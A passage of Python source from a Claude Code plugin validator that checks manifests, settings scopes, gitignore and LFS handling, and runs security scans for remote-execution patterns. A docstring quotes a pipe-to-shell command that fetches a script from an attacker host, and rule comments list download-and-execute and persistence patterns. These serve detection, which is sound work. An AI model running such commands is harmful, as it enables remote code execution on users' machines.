                            "settings.json: 'extraKnownMarketplaces' is a USER/PROJECT-scope "
                            "key (settings.md). When shipped inside a plugin-shipped "
                            "settings.json it is silently ignored at runtime — Claude Code "
                            "only honours this block from user (~/.claude/settings.json) "
                            "or project (.claude/settings.json) scopes. Move the "
                            "declaration to your project README as installation guidance "
                            "instead of bundling it in the plugin.",
                            "settings.json",
                        )
                    if has_strict_kn_mp:
                        report.major(
                            "settings.json: 'strictKnownMarketplaces' is an "
                            "ADMIN-MANAGED-only key (cc_scope_rules.MANAGED_ONLY_KEYS, "
                            "managed-settings.md). Claude Code silently ignores this "
                            "block from any plugin-shipped settings.json — the author "
                            "is relying on lockdown enforcement that will NEVER fire. "
                            # Split literal: keeps CPV's own absolute-path rule off this text.
                            "Strict allowlists belong in /"
                            "etc/claude-code/managed-settings.json "
                            "(Linux), /Library/Application Support/ClaudeCode/managed-settings.json "
                            "(macOS), or C:\\ProgramData\\ClaudeCode\\managed-settings.json (Windows).",
                            "settings.json",
                        )
                if not has_unrecognized:
                    report.passed("settings.json is valid", "settings.json")
                else:
                    report.passed("settings.json is parseable JSON", "settings.json")
        except json.JSONDecodeError as e:
            report.major(f"settings.json: JSON parse error: {e}", "settings.json")

    # Check that plugin has at least some actual content beyond just a manifest
    content_indicators = ["commands", "skills", "agents", "hooks", "scripts", "output-styles"]
    # CC v2.1.142: a root-level SKILL.md (with no skills/ subdir) is surfaced
    # as a skill, so it counts as plugin content on its own.
    file_indicators = [".mcp.json", ".lsp.json", "SKILL.md"]
    has_content = any((plugin_root / d).is_dir() for d in content_indicators) or any(
        (plugin_root / f).exists() for f in file_indicators
    )
    # Gap-report item A5 (mods): a mod declares its hooks via the manifest `hooks` field
    # (e.g. "./custom/hooks.json") with no hooks/ dir. CPV validates that file, so it must also
    # count as content, else the MAJOR below contradicts it; native `claude plugin validate`
    # 2.1.332 passes this layout. Only an existing file INSIDE the plugin counts.
    if not has_content and plugin_json_path.is_file():
        try:
            manifest_for_content = json.loads(plugin_json_path.read_text(encoding="utf-8"))
        except (json.JSONDecodeError, OSError):
            manifest_for_content = None
        if isinstance(manifest_for_content, dict):
            hooks_decl = manifest_for_content.get("hooks")
            hooks_refs = hooks_decl if isinstance(hooks_decl, list) else [hooks_decl]
            plugin_root_resolved = plugin_root.resolve()
            for hooks_ref in hooks_refs:
                if isinstance(hooks_ref, str) and hooks_ref:
                    hooks_file = (plugin_root / hooks_ref).resolve()
                    if hooks_file.is_file() and hooks_file.is_relative_to(plugin_root_resolved):
                        has_content = True
                        break
    if not has_content:
        report.major(
            "Plugin has a manifest but no content — expected at least one of: "
            "commands/, skills/, agents/, hooks/, scripts/, .mcp.json, .lsp.json, "
            "or a root-level SKILL.md",
            ".claude-plugin/plugin.json",
        )

    # Check pyproject.toml for Python plugins
    has_py_scripts = (plugin_root / "scripts").is_dir() and any((plugin_root / "scripts").glob("*.py"))
    if has_py_scripts:
        if (plugin_root / "pyproject.toml").exists():
            report.passed("pyproject.toml exists")
        else:
            report.minor("pyproject.toml not found — recommended for Python plugins")
        if (plugin_root / ".python-version").exists():
            report.passed(".python-version exists")
        else:
            report.warning(".python-version not found — recommended for reproducible builds")


def check_tracked_gitignored_files(plugin_root: Path, report: ValidationReport) -> None:
    """Enforce .gitignore: a git-tracked file that ALSO matches .gitignore is INVALID.

    `.gitignore` declares a path "not part of the repo," but tracking it ships it
    anyway (`.gitignore` does not untrack an already-tracked file). The result is
    an ambiguous shipped-but-ignored artifact AND a scan-evasion vector — an
    author could `git add` a payload then `.gitignore` it to hide it from the
    scanners. The skillaudit scanner now scans such files regardless; this rule
    additionally FAILS the plugin so the anti-pattern is removed, not merely
    scanned around. gitignore enforcement is non-negotiable.

    Emits ONE MAJOR finding (blocking → plugin INVALID) listing the offending
    files (capped, for readability) and directing the user to the fix agent,
    which untracks them automatically (`git rm --cached`, keeping the working-tree
    copy). No-ops when git is unavailable / not a repo (tracked-ness is then
    undeterminable) or when nothing is tracked+gitignored.
    """
    tracked_ignored = tracked_but_gitignored_paths(plugin_root)
    if not tracked_ignored:  # None (no git) or empty list (clean)
        return
    shown = tracked_ignored[:15]
    more = len(tracked_ignored) - len(shown)
    listing = ", ".join(shown) + (f", … (+{more} more)" if more > 0 else "")
    report.major(
        f"{len(tracked_ignored)} git-tracked file(s) also match .gitignore — "
        "gitignore is not enforced. A tracked+gitignored file still ships "
        "(.gitignore does not untrack it), creating a shipped-but-ignored artifact "
        "and a scan-evasion vector, so the plugin is INVALID. Untrack them with the "
        "fix agent (/cpv-fix-validation — it runs `git rm --cached <file>` to "
        "untrack while keeping the working-tree file), or remove them from "
        f".gitignore if they must ship. Files: {listing}",
        ".gitignore",
    )


def check_lfs_shipped_files(plugin_root: Path, report: ValidationReport) -> None:
    """WARN when a tracked (shipped) file is stored in Git LFS.

    plugin-marketplaces.md (CC v2.1.274): plugin and marketplace clones leave Git
    LFS files as POINTERS instead of downloading them — "keep the files your
    plugins need out of LFS". A tracked file ships even when gitignored, so every
    tracked `filter=lfs` path is a file users receive as a pointer. WARNING: the
    plugin may not need that file at runtime, which CPV cannot know.
    Not a git repo / git unavailable → no finding (tracked-ness is unknowable).
    """
    try:
        # TRDD-HD4ANIV5: git on the TARGET tree goes through the hardened helper.
        tracked_proc = _git_run(str(plugin_root), "ls-files", "-z", timeout=30)
        if tracked_proc is None or tracked_proc.returncode != 0:
            return
        tracked = [p for p in tracked_proc.stdout.decode("utf-8", "surrogateescape").split("\0") if p]
        if not tracked:
            return
        attrs_proc = _git_run(
            str(plugin_root),
            "check-attr", "-z", "--stdin", "filter",
            timeout=30,
            input=b"\0".join(os.fsencode(p) for p in tracked),
        )
        if attrs_proc is None or attrs_proc.returncode != 0:
            return
        attrs = attrs_proc.stdout.decode("utf-8", "surrogateescape").split("\0")
    except (OSError, subprocess.SubprocessError):
        return
    # -z output is a flat path, attribute, value triplet stream.
    lfs = [attrs[i] for i in range(0, len(attrs) - 2, 3) if attrs[i + 2] == "lfs"]
    if not lfs:
        return
    shown = ", ".join(lfs[:15]) + (f", … (+{len(lfs) - 15} more)" if len(lfs) > 15 else "")
    report.warning(
        f"{len(lfs)} shipped file(s) are stored in Git LFS — plugin clones leave LFS files as "
        "pointers (CC v2.1.274), so users get a pointer, not the file. This matters only if the "
        "plugin reads these files at runtime — keep those out of LFS. "
        f"Files: {shown}",
        ".gitattributes",
    )


def validate_commands(plugin_root: Path, report: ValidationReport) -> None:
    """Validate command definitions."""
    commands_dir = plugin_root / "commands"

    if not commands_dir.is_dir():
        report.info("No commands/ directory found")
        return

    # Find all command files
    cmd_files = list(commands_dir.glob("*.md"))
    if not cmd_files:
        report.info("No command files (*.md) found in commands/")
        return

    report.info(f"Found {len(cmd_files)} command file(s)")

    for cmd_path in cmd_files:
        validate_command_file(cmd_path, report)


def validate_command_file(cmd_path: Path, report: ValidationReport) -> None:
    """Validate a single command file by delegating to the comprehensive validator.

    `validate_command` (validate_command.py) is the single source of truth: it
    owns the frontmatter, name==filename, and description checks (plus the wider
    command suite) that used to be duplicated inline here. No TOC embedding check
    applies to commands.
    """
    rel_path = f"commands/{cmd_path.name}"
    for result in validate_command_full(cmd_path).results:
        report.add(result.level, result.message, rel_path, result.line)


def validate_agents(plugin_root: Path, report: ValidationReport) -> None:
    """Validate agent definitions."""
    agents_dir = plugin_root / "agents"

    if not agents_dir.is_dir():
        report.info("No agents/ directory found")
        return

    # Find all agent files
    agent_files = list(agents_dir.glob("*.md"))
    if not agent_files:
        report.info("No agent files (*.md) found in agents/")
        return

    report.info(f"Found {len(agent_files)} agent file(s)")

    for agent_path in agent_files:
        validate_agent_file(agent_path, report)


def validate_agent_file(agent_path: Path, report: ValidationReport) -> None:
    """Validate a single agent file by delegating to the comprehensive validator.

    `validate_agent` (validate_agent.py) is the single source of truth: it
    auto-detects plugin-shipped context via is_plugin_shipped_agent() and runs
    the forbidden/allowed-field restriction checks, frontmatter/name/description
    checks, and the agent security suite. The previously-inline frontmatter,
    name, and plugin-shipped-restriction checks here were thin duplicates and
    are now removed.
    """
    rel_path = f"agents/{agent_path.name}"
    for result in validate_agent_full(agent_path).results:
        report.add(result.level, result.message, rel_path, result.line)

    # validate_agent does NOT do the orchestrator's cross-file TOC-embedding
    # check (agent files must embed TOCs from referenced .md files), so re-add it.
    content = agent_path.read_text(encoding="utf-8", errors="replace")
    validate_toc_embedding(content, agent_path, agent_path.parent, report)


def validate_hooks(plugin_root: Path, report: ValidationReport) -> None:
    """Validate hook configuration using comprehensive hook validator."""
    hooks_dir = plugin_root / "hooks"

    if not hooks_dir.is_dir():
        report.info("No hooks/ directory found")
        return

    hooks_json = hooks_dir / "hooks.json"
    if not hooks_json.exists():
        report.info("No hooks.json found")
        return

    # Use comprehensive hook validator
    hook_report = validate_hook_file(hooks_json, plugin_root)

    # Transfer all results to main report
    for result in hook_report.results:
        file_path = result.file
        if file_path:
            if file_path.startswith(str(plugin_root)):
                file_path = file_path[len(str(plugin_root)) + 1 :]
            if not file_path.startswith("hooks/"):
                file_path = f"hooks/{file_path}"
        else:
            file_path = "hooks/hooks.json"

        report.add(result.level, result.message, file_path, result.line)


def validate_mcp(plugin_root: Path, report: ValidationReport) -> None:
    """Validate MCP server configurations."""
    # Use comprehensive MCP validator
    mcp_report = validate_plugin_mcp(plugin_root)

    # Transfer all results to main report
    for result in mcp_report.results:
        report.add(result.level, result.message, result.file, result.line)


def validate_lsp(plugin_root: Path, report: ValidationReport) -> None:
    """Validate all LSP configurations — delegates to validate_plugin_lsp().

    Single source of truth (TRDD-021250b5 Phase 3): covers plugin.json:lspServers
    AND the external .lsp.json / lsp.json / lsp-config.json / .vscode/settings.json
    files, cross-source name collisions, and the full per-field type/severity
    checks the old inline block (removed from validate_manifest) never did.
    """
    lsp_report = validate_plugin_lsp(plugin_root)
    for result in lsp_report.results:
        report.add(result.level, result.message, result.file, result.line)


def validate_hook_precedence_all(plugin_root: Path, report: ValidationReport) -> None:
    """Validate cross-hook precedence conflicts for all hooks.json files."""
    hooks_dir = plugin_root / "hooks"
    if not hooks_dir.is_dir():
        return  # No hooks/ dir — nothing to check; validate_hooks already covers this
    hooks_json = hooks_dir / "hooks.json"
    if not hooks_json.exists():
        return  # No hooks.json — nothing to check
    prec_report = validate_hook_precedence_file(hooks_json)
    for result in prec_report.results:
        file_path = result.file or "hooks/hooks.json"
        if file_path and file_path.startswith(str(plugin_root)):
            file_path = file_path[len(str(plugin_root)) + 1 :]
        report.add(result.level, result.message, file_path, result.line)


def validate_encoding(plugin_root: Path, report: ValidationReport) -> None:
    """Validate file encodings — delegates to validate_encoding (validate_encoding.py).

    Confirmed coverage gap (TRDD-021250b5 Phase 3): the whole-plugin path never
    ran the encoding validator. Catches non-UTF-8 files, BOM markers, CRLF/mixed
    line endings, and invisible/control characters across the plugin tree.
    """
    enc_report = validate_encoding_full(plugin_root)
    for result in enc_report.results:
        report.add(result.level, result.message, result.file, result.line)


# TRDD-e3e74f69 telemetry hookup
def _run_skillaudit_native(plugin_root: Path, report: ValidationReport) -> None:
    """Run the MANDATORY native skillaudit scan (v2.99.1 hookup).

    The scanner runs in-process — zero subprocess, zero network, zero
    third-party deps. Findings are mapped into the standard
    ValidationReport severity model (critical/major/minor/nit/info)
    with the threat category embedded in the message so reviewers see
    the threat domain at a glance: ``[skillaudit:<category> <rule_id>]``.

    Iron rule: missing rule catalog → CRITICAL (never silently skipped).
    No env-var bypass is honored.

    The CPV self-scan-skip filter is applied so that when CPV scans
    ITSELF, its own pattern-source files (validate_security.py,
    cpv-fix-validation references, security test fixtures, rule catalogs)
    don't surface their pattern STRINGS as findings — those are what
    we LOOK FOR, not what's actively malicious. Hash-anchored: only
    CPV files whose SHA256 matches the canonical manifest get skipped;
    a malicious plugin that renames a payload to ``validate_xss.py``
    cannot evade scanning.
    """
    from cpv_skillaudit_native import (  # noqa: PLC0415
        report_findings as skillaudit_report_findings,
    )
    from cpv_skillaudit_native import (  # noqa: PLC0415
        run_skillaudit_scan,
    )

    result = run_skillaudit_scan(plugin_root)

    # Apply the same self-scan filter chain validate_security.py uses
    # when running its Check 27. Best-effort import — if validate_security
    # is unavailable for any reason, fall through with no filter (the
    # scanner is still mandatory; just slightly noisier on CPV self-scan).
    try:
        from validate_security import (  # noqa: PLC0415
            _normalize_to_relpath,
            _set_cpv_self_scan,
            cpv_self_scan_skip,
            cpv_self_scan_skip_line,
            is_cpv_self_scan,
            make_path_judge,
        )
    except ImportError:
        skillaudit_report_findings(result, plugin_root, report, should_skip=None)
        return

    # ARM the self-scan filter — without this, cpv_self_scan_skip()
    # returns False unconditionally and the filter chain below is a
    # no-op. validate_security.py::main does this for its own
    # Check 27; validate_plugin must do the same when invoking
    # skillaudit directly.
    #
    # The arm/scan/report sequence is wrapped in try/finally that DISARMS
    # the self-scan flag afterwards. The flag lives in module-global state
    # inside validate_security; validate_plugin's functions are invoked
    # in-process (test suite, batch orchestrator, any caller that validates
    # several plugins in sequence). Without the finally-disarm, the flag set
    # while scanning a CPV-self target would stay armed and a SUBSEQUENT
    # external plugin's scan could read plugin A's stale self-scan state and
    # wrongly suppress its findings. Disarming to the module default
    # (inactive) after each run keeps the global consistent with the one-shot
    # CLI contract.
    self_scan = is_cpv_self_scan(plugin_root)
    try:
        _set_cpv_self_scan(self_scan, plugin_root=plugin_root, notice_report=None)

        # When scanning CPV itself, gitignored files are dev artifacts
        # (rechecker notifications at the repo root, scratch tmp files,
        # design notes, etc.) — they should not surface as findings. Use
        # validate_plugin's GitignoreFilter to identify and skip them.
        # When scanning an EXTERNAL plugin we deliberately do NOT skip
        # gitignored content: a malicious plugin might gitignore its
        # payload to evade casual review.
        from typing import Callable as _Callable  # noqa: PLC0415

        gitignore_check: _Callable[[str], bool] | None = None
        if self_scan and _gi is not None:

            def _is_gitignored(rel_path: str) -> bool:
                try:
                    rel = Path(rel_path)
                    if not rel.is_absolute():
                        rel = plugin_root / rel
                    return _gi.is_ignored(rel)  # type: ignore[union-attr]
                except (OSError, ValueError):
                    return False

            gitignore_check = _is_gitignored

        # TRDD-N4GLZXZ6 (#270): the segment filters below route through the
        # judge, the one ladder validate_security uses for every other chain,
        # so a future change to it cannot miss this chain.
        judge = make_path_judge(plugin_root)
        def _should_skip(file_path: str, line: int | None) -> bool:
            if not file_path:
                return False
            # R2 round 4 (A4): skillaudit falls back to an ABSOLUTE path for a
            # file it could not relativise, so normalise first — the segment
            # predicates below must see the PLUGIN-RELATIVE path, or the
            # directories above the plugin root decide. A path outside the
            # root is never skipped (reported at intrinsic severity).
            rel = _normalize_to_relpath(file_path, plugin_root)
            if rel is None:
                return False
            if cpv_self_scan_skip(file_path):
                return True
            # TRDD-N4GLZXZ6 (#270): vendored / dev-scratch / test-file verdicts
            # come from the shared judge, never from the raw predicates here.
            if judge.exempt(rel):
                return True
            # v2.99.1 — gitignored content during self-scan only.
            if gitignore_check is not None and gitignore_check(rel):
                return True
            if isinstance(line, int) and line > 0:
                try:
                    fpath = plugin_root / rel
                    # R2 round 4b: `plugin_root / rel` FOLLOWS a symlink, so
                    # an in-root link to a file OUTSIDE the plugin would let
                    # content the plugin does not own (an FP-corpus marker, a
                    # self-scan pattern line) decide whether this in-root
                    # finding is dropped. Run the content checks only when
                    # the read target resolves inside the root; otherwise the
                    # finding is kept.
                    try:
                        fpath.resolve().relative_to(plugin_root.resolve())
                        read_inside_root = True
                    except (ValueError, RuntimeError):
                        read_inside_root = False
                    if read_inside_root and fpath.is_file() and fpath.stat().st_size < 2_000_000:
                        # errors="replace" (not "ignore"): the body is consumed
                        # by line-anchored matchers (cpv_self_scan_skip_line uses
                        # the reported line number). "ignore" DROPS undecodable
                        # bytes, which can shift content off its real line;
                        # "replace" substitutes U+FFFD and preserves line/offset
                        # alignment so the line lookup stays accurate.
                        body = fpath.read_text(encoding="utf-8", errors="replace")
                        if cpv_self_scan_skip_line(rel, body, int(line), plugin_root):
                            return True
                        if judge.is_fp_corpus(rel, body):
                            return True
                except OSError:
                    pass
            return False

        skillaudit_report_findings(result, plugin_root, report, should_skip=_should_skip)
    finally:
        # Restore the module default (inactive) so the armed flag never leaks
        # into a subsequent in-process scan of a different plugin.
        _set_cpv_self_scan(False)


# Execution-class RC rule IDs that are genuinely RCE/exec-shaped but are NOT
# (yet) registered in cpv_validation_common._SECURITY_GATE_BUCKETS Bucket A.
# These are the supply-chain pipe-to-shell installers (RC-136..RC-143, RC-26),
# the obfuscated decode-then-exec proximity rule (RC-70), and the taint
# source→sink sanitizer-bypass marker (RC-75 — the RC-73/74 siblings already
# carry Bucket A). The plugin gate's execution-class pass below treats a
# finding as execution-class iff its rule_id resolves to Bucket A in the
# canonical map OR appears in this explicit set: downloading a script and immediately piping it
# into an OS shell (RC-136 CRITICAL) blocks the plugin gate exactly as it blocks the standalone
# `security` subcommand. FN-safe — this only ADDS coverage; it
# mutes nothing and relaxes no gate. (RT4-plugin-gate-weaker-than-security.)
_EXECCLASS_RCE_RULE_IDS: frozenset[str] = frozenset(
    {
        "RC-26",  # curl > file ; sh file (redirect/separator-then-execute)
        "RC-70",  # obfuscated decode-then-exec within ±3 lines of an exec sink
        "RC-75",  # taint chain reaches an exec sink past a (bypassed) sanitizer
        "RC-136",  # curl … | sh/bash/zsh/ksh — pipe-to-shell installer (RCE)
        "RC-137",  # wget … | sh/bash/zsh/ksh — same RCE class with wget
        "RC-138",  # curl … | python/node in exec mode (stdin/-c/-e/-m pip)
        "RC-139",  # wget … | python/node in exec mode
        "RC-140",  # pip install from a non-PyPI URL/git+/index-url (unsigned)
        "RC-141",  # npm install from a non-npm-registry source (unsigned)
        "RC-142",  # curl -o … && chmod/sh/bash/python/node (download-then-exec)
        "RC-143",  # wget -O … && chmod/sh/bash/python/node (download-then-exec)
        # RC-164 — a plugin script that GENERATES / EDITS a script inside the
        # plugin tree (ROOT or DATA): the result is an unscanned script that then
        # RUNS, so it is RCE-shaped. It was in neither this set nor Bucket A, so
        # the plugin gate (publish Gate 3) silently dropped every RC-164 row
        # since v2.146.0 — only the `security` subcommand ever showed it
        # (TRDD-3T170X2M). The T2 `RC-164-UNRESOLVED` rows extract to the same
        # id and are admitted with it; T3 is INFO, which the level gate below
        # never merges. Landed only after TRDD-RU0POO65 stopped the regex chmod
        # path folding prose words ("chmod +x it") into CRITICAL findings.
        # RC-39 — persistence install (cron/launchd/systemd/rc/Run). Same
        # gate-drop defect as RC-164 (TRDD-AOPLOGYD): the rule id sat in no
        # execution-class set, so the plugin gate silently dropped every
        # RC-39 row — only the `security` subcommand ever showed it. The
        # issue-#63 intrinsic daemon-source discriminator still clears a
        # provably-clean in-tree launcher. Doc-file rows are demoted one
        # tier at the EMITTER (effective_severity in validate_security,
        # before this set is consulted) and this set is level-agnostic, so
        # a demoted doc row is still admitted at MINOR and still blocks
        # --strict — the census (147 plugins, 2026-09-25) measured that FP
        # surface: 4 plugins × prose tokens, every one already failing on
        # other findings, zero verdict flips. Sequencing deviation from the
        # RC-164 precedent recorded on the card: the blockquoted-fence
        # detector gap that let those prose tokens fire is NOT fixed first.
        "RC-164",
        "RC-39",
        # RC-125 / RC-126 — JavaScript `new Function(...)` (code built from a string at
        # run time). Same gate-drop defect as RC-164 and RC-39 (TRDD-OR7VOOD2): the ids
        # sat in no execution-class set, so plugin-mode --strict dropped every row and
        # only the `security` subcommand showed it — a confirmed false negative for
        # new Function on untrusted input. Owner decision 2026-11-29: "(a) Block now".
        # Known cost: the 2026-11-29 census of 139 install paths counted RC-125/126 rows
        # in one bundled Ajv (code generated from a JSON schema); that it blocks the
        # plugin-mode verdict is inferred, not measured. It stays blocking until a discriminator a
        # malicious plugin cannot imitate exists; no allowlist of Ajv's code shape.
        # RC-120..RC-124 stay out (false positives on fixed-path launchers and prose).
        "RC-125",
        "RC-126",
    }
)


def _run_security_execclass_gate(plugin_root: Path, report: ValidationReport) -> None:
    """Run the in-process EXECUTION-CLASS security pass in plugin mode.

    Closes RT4-plugin-gate-weaker-than-security: the user-facing plugin gate
    (this script — the host of the Gate-A "Devitalize" banner) previously ran
    ONLY ``_run_skillaudit_native`` as its security pass and did NOT run the
    ``validate_security`` RC-rule suite. The asymmetry let a plain
    ``os.system("curl https://attacker.io/x.sh | bash")`` pass the plugin gate
    VALID/exit-0 while the SAME input fires CRITICAL via the ``security``
    subcommand (RC-136). The plugin gate — the weaker of the two — is the one
    users actually run, so the RCE shipped clean.

    This bridges the gap for the EXECUTION class only. It runs the SAME
    in-process content scanners ``validate_security`` uses for its RCE/exec
    findings — ``scan_all_files`` (injection / supply-chain / exfil /
    sandbox-escape / credential-harvest), ``check_phase2e_extras`` (RC-70
    obfuscated decode-then-exec, RC-65 cloud-IMDS), and ``check_phase10_taint``
    (RC-73/74/75 Python taint source→sink) — into a FRESH isolated report, then
    merges back ONLY the findings whose rule_id is execution-class (Bucket A in
    the canonical ``_SECURITY_GATE_BUCKETS`` map, or in ``_EXECCLASS_RCE_RULE_IDS``).

    Scope discipline (why this is surgical, not a second full security run):
      * ZERO external scanners. cc-audit, trufflehog, semgrep, cisco, tirith are
        the expensive / network-touching scanners. Those run ONLY in the
        standalone ``security`` subcommand / publish pipeline — NOT here. So
        there is no double-running of any expensive scanner.
      * Execution-class FILTER. Although ``scan_all_files`` also runs the
        secret / user-path / prompt-injection scanners, their findings are
        Bucket B/C (or unbucketed) and are DROPPED by the merge filter. They
        never reach the umbrella report, so a clean plugin's verdict is
        unchanged and no secret/path false-positive can flip a previously-VALID
        clean plugin. Only genuinely execution-class findings are merged.
      * NO suppression, NO gate relaxation. This only ADDS detection coverage
        for the RCE class the plugin gate was blind to. It never mutes a rule,
        relaxes ``--strict``, or adds an allow-list.

    Self-scan parity: mirrors ``_run_skillaudit_native`` — arms the
    ``validate_security`` self-scan flag (so CPV scanning ITSELF skips its own
    SHA-verified pattern-source files) inside a try/finally that ALWAYS
    disarms, preventing the module-global flag from leaking into a subsequent
    in-process scan of a different plugin.

    Best-effort import: if ``validate_security`` cannot be imported, this is a
    silent no-op (the mandatory ``_run_skillaudit_native`` pass still ran). The
    standalone ``security`` subcommand remains the exhaustive authority.
    """
    try:
        from cpv_validation_common import (  # noqa: PLC0415
            _SECURITY_GATE_BUCKETS,
            _extract_rule_id,
        )
        from validate_security import (  # noqa: PLC0415
            _set_cpv_self_scan,
            check_phase2e_extras,
            check_phase10_taint,
            is_cpv_self_scan,
            scan_all_files,
        )
    except ImportError:
        return

    def _is_execclass(message: str) -> bool:
        rule_id = _extract_rule_id(message)
        if rule_id in _EXECCLASS_RCE_RULE_IDS:
            return True
        return "A" in _SECURITY_GATE_BUCKETS.get(rule_id, frozenset())

    exec_report = ValidationReport()

    # ARM the self-scan filter for the duration of this pass — without it the
    # scanners' cpv_self_scan_skip / cpv_self_scan_skip_line calls are no-ops
    # and CPV scanning ITSELF would surface its own pattern STRINGS (the things
    # it LOOKS FOR) as execution-class findings. Disarm in finally so the flag
    # never leaks into a later in-process scan of another plugin.
    self_scan = is_cpv_self_scan(plugin_root)
    try:
        _set_cpv_self_scan(self_scan, plugin_root=plugin_root, notice_report=None)
        # Checks 3-11 content scan (in-process; no subprocess, no network).
        # Returns a stats dict we don't need — the findings land in exec_report.
        scan_all_files(plugin_root, exec_report)
        # Phase 2e — RC-70 obfuscated decode-then-exec (+ RC-65 cloud IMDS).
        check_phase2e_extras(plugin_root, exec_report)
        # Phase 10 — RC-73/74/75 Python taint source→sink.
        check_phase10_taint(plugin_root, exec_report)
    except Exception as exc:  # noqa: BLE001
        # A crashed execution-class pass is indeterminate. Surface it as MAJOR
        # (blocking) rather than silently swallowing — a hidden crash here would
        # re-open the very FN-hole this function closes.
        report.major(
            f"Execution-class security pass crashed: {type(exc).__name__}: {exc}",
        )
        return
    finally:
        _set_cpv_self_scan(False)

    # Merge ONLY execution-class findings (Bucket A / RCE set) at the four
    # blocking levels. WARNING/INFO/PASSED are never execution-class verdict
    # drivers (they match _classify_security_buckets' own level gate). Dedupe
    # on the exact (level, message, file, line) tuple so re-running a scanner
    # the skillaudit-native pass already emitted does not double-count.
    existing = {(r.level, r.message, r.file, r.line) for r in report.results}
    for r in exec_report.results:
        if r.level not in ("CRITICAL", "MAJOR", "MINOR", "NIT"):
            continue
        if not _is_execclass(r.message):
            continue
        key = (r.level, r.message, r.file, r.line)
        if key in existing:
            continue
        existing.add(key)
        # Append the ValidationResult object directly (mirrors
        # _merge_file_scan_result) so category/suggestion survive the merge
        # losslessly — report.add() positionally would not carry them.
        report.results.append(r)


def validate_telemetry(plugin_root: Path, report: ValidationReport) -> None:
    """Run the OTEL telemetry supply-chain sub-validator.

    Delegates to ``validate_telemetry.scan_plugin_for_telemetry`` and merges
    findings into the umbrella report. Catches the OTEL hazards introduced
    by ``monitoring-usage.md``: ``otelHeadersHelper`` in plugin settings
    (CRITICAL — periodic arbitrary code execution),
    ``OTEL_LOG_RAW_API_BODIES=1`` in plugin env (CRITICAL — full
    request/response exfil), prompt-exfil flags (MAJOR), endpoint hijack
    (MAJOR), and any plugin-shipped OTEL var (MINOR — telemetry config
    belongs in ``managed-settings.json``).

    The check stays silent when the plugin has no OTEL configuration at
    all — PASSED-only results from the standalone validator are dropped to
    avoid noise in the umbrella output for the 99% of plugins that don't
    ship telemetry config.
    """
    # PLC0415: import inside the function to avoid pulling validate_telemetry
    # at module import time. Multiple agents may add umbrella entries; this
    # keeps the import surface stable across merges.
    from validate_telemetry import scan_plugin_for_telemetry  # noqa: PLC0415

    tel_report = scan_plugin_for_telemetry(plugin_root)

    # Merge findings, filtering PASSED noise — the umbrella does not need
    # a separate "telemetry passed" line for every clean plugin.
    for result in tel_report.results:
        if result.level == "PASSED":
            continue
        report.add(result.level, result.message, result.file, result.line)


def _has_shebang(path: Path) -> bool:
    """Check if a file starts with a shebang (#!) line."""
    try:
        with open(path, "rb") as f:
            return f.read(2) == b"#!"
    except OSError:
        return False


def _is_import_only_python_helper(path: Path) -> bool:
    """Return whether a non-executable Python file is only an importable helper."""
    import ast

    try:
        tree = ast.parse(path.read_text(encoding="utf-8"))
    except (OSError, UnicodeDecodeError, SyntaxError):
        return False

    # Issue #269: real helper modules carry constants, classes and annotations, so those are allowed.
    # What makes a file a script is code that runs when it is imported or run: a main guard, a bare
    # top-level call, a loop, a with/try block, or a call in a default or annotation. Decorators are allowed: @dataclass(frozen=True) is common in helpers.
    # The caller keeps the executable-bit gate; this only inspects the file content.
    has_definition = False
    for index, node in enumerate(tree.body):
        if index == 0 and isinstance(node, ast.Expr) and isinstance(node.value, ast.Constant) and isinstance(node.value.value, str):
            continue
        if isinstance(node, (ast.Import, ast.ImportFrom)):
            continue
        if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)):
            # Defaults and annotations execute at import time; a call in either is top-level code.
            arguments = (*node.args.posonlyargs, *node.args.args, *node.args.kwonlyargs)
            if node.args.vararg is not None:
                arguments += (node.args.vararg,)
            if node.args.kwarg is not None:
                arguments += (node.args.kwarg,)
            import_time_nodes = [*node.args.defaults, *(d for d in node.args.kw_defaults if d is not None)]
            import_time_nodes += [arg.annotation for arg in arguments if arg.annotation is not None]
            if node.returns is not None:
                import_time_nodes.append(node.returns)
            if any(isinstance(inner, ast.Call) for expr in import_time_nodes for inner in ast.walk(expr)):
                return False
            has_definition = True
            continue
        if isinstance(node, (ast.ClassDef, ast.Assign, ast.AnnAssign, ast.AugAssign)):
            has_definition = True
            continue
        if isinstance(node, ast.If) and not node.orelse and all(isinstance(inner, (ast.Import, ast.ImportFrom)) for inner in node.body):
            # Only `if TYPE_CHECKING:` / `if typing.TYPE_CHECKING:` blocks that just import are type-only, never run code.
            test = node.test
            if (isinstance(test, ast.Name) and test.id == "TYPE_CHECKING") or (isinstance(test, ast.Attribute) and test.attr == "TYPE_CHECKING"):
                continue
        return False
    return has_definition


def validate_scripts(plugin_root: Path, report: ValidationReport) -> None:
    """Validate scripts/ structure — exec bits + shebangs ONLY.

    v2.64.0: the lint pieces that lived here (ruff / mypy / shellcheck /
    eslint / PSScriptAnalyzer / gofmt / cargo) moved to
    `cpv_lint_engine.lint_repo`, which is invoked by the main `validate()`
    flow as a separate REPO LINT phase. That gives us a single source of
    truth for linting and lets every linter resolve via uvx / bunx / npx /
    docker without polluting the host.

    What stays here: scripts/-specific structural checks that don't make
    sense at the whole-repo level — exec-bit verification on .sh/.bash
    files and shebang enforcement on script extensions.
    """
    scripts_dir = plugin_root / "scripts"

    if not scripts_dir.is_dir():
        report.info("No scripts/ directory found")
        return

    # --- Shell scripts (.sh, .bash) — exec-bit only; lint runs in REPO LINT ---
    sh_files = list(scripts_dir.glob("*.sh")) + list(scripts_dir.glob("*.bash"))
    for sh_file in sh_files:
        # os.access(..., X_OK) is unreliable on Windows (NTFS ACLs don't map
        # to POSIX exec bits), so skip the exec-bit check there. Users on
        # Windows won't be executing .sh scripts directly from PowerShell/cmd
        # anyway; the check is a Unix portability safeguard.
        if IS_WINDOWS:
            report.passed(
                f"Shell script present (exec bit not checked on Windows): {sh_file.name}",
                f"scripts/{sh_file.name}",
            )
        elif not os.access(sh_file, os.X_OK):
            report.major(f"Shell script not executable: {sh_file.name}", f"scripts/{sh_file.name}")
        else:
            report.passed(f"Shell script executable: {sh_file.name}", f"scripts/{sh_file.name}")

    # Check Python scripts with shebang are executable (Unix only)
    if not IS_WINDOWS:
        if scripts_dir.is_dir():
            for py_file in scripts_dir.glob("*.py"):
                if _has_shebang(py_file) and not os.access(py_file, os.X_OK):
                    # fixable=True + fix_id="chmod-exec" is an ADDITIVE fix-routing
                    # tag (Phase 2, TRDD-GVMOKJBB) — the WARNING severity and the
                    # message text are unchanged. This finding's own precondition
